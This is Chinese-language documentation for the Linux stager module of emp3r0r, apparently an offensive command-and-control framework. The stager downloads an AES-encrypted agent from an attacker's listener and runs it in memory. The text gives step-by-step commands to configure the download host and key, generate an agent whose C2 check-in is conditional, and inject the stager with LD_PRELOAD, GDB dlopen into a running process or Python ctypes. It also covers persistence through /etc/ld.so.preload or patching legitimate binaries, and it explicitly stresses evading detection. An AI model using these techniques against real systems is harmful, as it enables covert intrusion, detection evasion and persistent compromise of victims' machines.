# Linux Stager

Linux stager 是一个小型可执行文件或共享库，旨在下载并执行完整的 emp3r0r agent payload。它支持 AES 加密和压缩，以规避检测并确保安全投递。

## 特性

- **占用空间小**：下载和执行 agent 的代码极简。
- **加密**：使用 AES-128-CTR 解密 payload。
- **压缩**：支持 DEFLATE 压缩以减小 payload 大小。
- **灵活投递**：通过 HTTP 下载 payload。
- **格式**：可以构建为 ELF 可执行文件或共享对象 (`.so`)。
- **隐蔽性**：**强烈推荐**使用 `.so` 格式以实现隐蔽性。它可以加载到现有进程中或通过 `LD_PRELOAD` 执行，与独立可执行文件相比，检测难度显著增加。

## 配置

stager 通过 emp3r0r 控制台中的 `stager` 模块进行配置。

### 选项

| 选项            | 描述                                             | 默认值  |
| :-------------- | :----------------------------------------------- | :------ |
| `BUILD_EXE`     | 构建为可执行文件 (`yes`) 或共享对象 (`no`)。     | `no`    |
| `ARCH`          | 目标架构 (`amd64`, `386`, `arm`, `riscv64`)。    | `amd64` |
| `DOWNLOAD_HOST` | 托管 payload 的 emp3r0r 监听器（或其反向代理）。 |         |
| `DOWNLOAD_PORT` | HTTP 服务器的端口。                              | `8000`  |
| `DOWNLOAD_PATH` | 服务器上 payload 的路径 (例如 `/agent`), 仅用于 HTTP。        | `/`     |
| `DOWNLOAD_KEY`  | 用于加密 payload 的 AES 密钥。                   |         |
| `LISTENER_TYPE` | 监听器协议类型: `HTTP`, `TCP`, 或 `UDP`。                         | `HTTP`  |

## 使用方法

1.  **启动监听器**：用 emp3r0r 监听器提供加密的 agent payload（可以做反向代理，但 stager 无法从任意服务器下载）。
2.  **配置 Stager**：
    ```bash
    use stager
    set DOWNLOAD_HOST 192.168.1.100
    set DOWNLOAD_PORT 8080
    set DOWNLOAD_PATH /agent.enc
    set DOWNLOAD_KEY my_secret_key
    set BUILD_EXE no
    set ARCH amd64
    run
    ```
    同时生成启用条件 C2 的 agent，只有指示器在线时才回连：
    ```bash
    generate --type linux_executable --arch amd64 \
      --indicator https://example.com/ok.txt \
      --indicator-wait-min 60 --indicator-wait-max 180
    ```
    （`--indicator-wait-max` 必须 > 0 才会启用条件 C2，详见 `generate -h`）。
3.  **部署**：上传 `stager.so`（推荐）或 `stager` 到目标。
4.  **执行**：
    - **共享对象 (`.so`)**：
      - **LD_PRELOAD**（最简单）：
        ```bash
        LD_PRELOAD=./stager.so ls
        ```
      - **GDB** 注入（需要 `ptrace`）：
        ```bash
        gdb -n -q -batch -ex "attach <PID>" -ex "call dlopen(\"/path/to/stager.so\", 2)" -ex "detach" -ex "quit"
        ```
      - **语言运行时**：
        ```bash
        python3 -c 'import ctypes; ctypes.CDLL("./stager.so")'
        ```
      - **持久化**：写入 `/etc/ld.so.preload`（root），或用 `elf_patch` 给合法二进制加依赖。
    - **可执行文件**：直接运行 `./stager`

这样，stager 内存解密并启动 agent，agent 在指示器确认前不会连 C2，提升隐蔽性。

## 手动编译

您也可以从位于 `core/modules/stager/` 的源代码手动编译 stager。

```bash
cd core/modules/stager
# 如果需要，编辑 stager.c 以设置宏，或通过 make 传递
make stager_so
```
